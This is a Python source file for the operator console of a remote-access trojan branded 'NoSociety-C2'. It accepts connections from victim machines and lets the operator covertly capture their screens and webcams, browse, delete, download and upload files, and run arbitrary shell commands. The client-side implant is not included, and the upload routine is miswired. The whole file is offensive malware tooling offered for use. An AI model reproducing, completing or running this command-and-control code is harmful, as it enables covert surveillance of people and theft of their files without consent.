import socket
import threading
from PIL import Image
import struct

clients = {}

def print_banner():
    banner = r"""
███╗   ██╗ ██████╗ ███████╗ ██████╗  ██████╗██╗███████╗████████╗██╗   ██╗      ██████╗██████╗ 
████╗  ██║██╔═══██╗██╔════╝██╔═══██╗██╔════╝██║██╔════╝╚══██╔══╝╚██╗ ██╔╝     ██╔════╝╚════██╗
██╔██╗ ██║██║   ██║███████╗██║   ██║██║     ██║█████╗     ██║    ╚████╔╝█████╗██║      █████╔╝
██║╚██╗██║██║   ██║╚════██║██║   ██║██║     ██║██╔══╝     ██║     ╚██╔╝ ╚════╝██║     ██╔═══╝ 
██║ ╚████║╚██████╔╝███████║╚██████╔╝╚██████╗██║███████╗   ██║      ██║        ╚██████╗███████╗
╚═╝  ╚═══╝ ╚═════╝ ╚══════╝ ╚═════╝  ╚═════╝╚═╝╚══════╝   ╚═╝      ╚═╝         ╚═════╝╚══════╝                                                                                             
Created by Fs0xy                                                        @Fs0xy_2222 (telegram)                                     
    """
    print("\033[91m" + banner + "\033[0m") 
    print("\033[91m===========================================================\033[0m")
    print("   server started! type 'help' to see available commands")
    print("\033[91m===========================================================\033[0m")

def show_help(mode="main"):
    if mode == "main":
        print("\n--- HELP MENU ---")
        print("list             : Show all connected clients")
        print("control <name>   : Select a client to control")
        print("help             : Show this menu")
        print("exit             : Close the server")
        print("control a PC then type 'help' for more commands")
    else:
        print("\n--- COMMANDS ---")
        print("calc             : Open Calculator on client(idk why i added ts)")
        print("screen           : Capture screen (saves as .jpg)")
        print("webcam           : Capture webcam (saves as .jpg)")
        print("dir              : List files in current directory")
        print("cd <path>        : Change directory")
        print("delete <file>    : Delete a file (type 'delete' then the filename)")
        print("download <file>  : Download a file from client")
        print("upload <file>    : Upload a file to client")
        print("back             : Return to main menu")
        print("shell <cmd>      : Run any terminal command (or just type the command)")
        print("help             : Show this menu")

def handle_client(conn, addr):
    try:
        name = conn.recv(1024).decode().strip()
        clients[name] = conn
        print(f"\n\033[92m[+] desktop {name} ({addr}) connected\033[0m")
        print("NoSociety> ", end="") 
    except:
        pass

def start_server():
    print_banner()
    
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind(('127.0.0.1', 9999))
    server.listen()

    threading.Thread(target=accept_clients, args=(server,), daemon=True).start()

    current_client = None
    while True:
        cmd = input("NoSociety> ").strip()
        
        if cmd == 'help':
            if current_client:
                show_help("client")
            else:
                show_help("main")
        
        elif cmd == 'list':
            if not clients:
                print("No clients connected yet.")
            else:
                print("Connected machines:", list(clients.keys()))
        
        elif cmd == 'exit':
            print("Shutting down ")
            break
        
        elif cmd.startswith('control '):
            name = cmd[8:].strip()
            if name in clients:
                current_client = name
                print(f"\033[93m--- Controlling: {name} ---\033[0m")
                print("Type 'help' to see control commands")
            else:
                print(f"Machine {name} not found in list!")
        
        elif cmd == 'back':
            current_client = None
            print("Returned to main menu")
        
        elif current_client:
            try:
                conn = clients[current_client]
                conn.send(cmd.encode())
                
                if cmd == 'screen':
                    size = struct.unpack("!I", conn.recv(4))[0]
                    data = conn.recv(size)
                    filename = f"{current_client}_screen.jpg"
                    with open(filename, "wb") as f: f.write(data)
                    print(f"Screen captured! Opening {filename}...")
                    img = Image.open(filename)
                    img.show()
                
                elif cmd == 'webcam':
                    size = struct.unpack("!I", conn.recv(4))[0]
                    data = conn.recv(size)
                    filename = f"{current_client}_webcam.jpg"
                    with open(filename, "wb") as f: f.write(data)
                    print(f"Webcam captured Opening {filename}")
                    img = Image.open(filename)
                    img.show()
                    
                elif cmd == 'download':
                    filename = input("Enter filename to download: ")
                    conn.send(filename.encode())
                    size = struct.unpack("!I", conn.recv(4))[0]
                    data = conn.recv(size)
                    with open("down_" + filename, "wb") as f: f.write(data)
                    print(f"Downloaded {filename} successfully.")
                
                elif cmd == 'upload':
                    filename = input("Enter filename to upload: ")
                    conn.send(filename.encode())
                    size = struct.unpack("!I", conn.recv(4))[0]
                    data = conn.recv(size)
                    with open("uploaded_file", "wb") as f: f.write(data)
                    print("Uploaded successfully")
                
                else:
                    response = conn.recv(4096).decode()
                    print(response)
            except Exception as e:
                print(f"Error controlling {current_client}: {e}")
                if current_client in clients:
                    del clients[current_client]
                current_client = None
                print("Connection lost. Returned to main menu.")
        else:
            if cmd not in ['list', 'help'] and not cmd.startswith('control'):
                print("\033[93mPlease select a machine first using: control <name>\033[0m")

def accept_clients(server):
    while True:
        conn, addr = server.accept()
        threading.Thread(target=handle_client, args=(conn, addr), daemon=True).start()

if __name__ == "__main__":
    start_server()
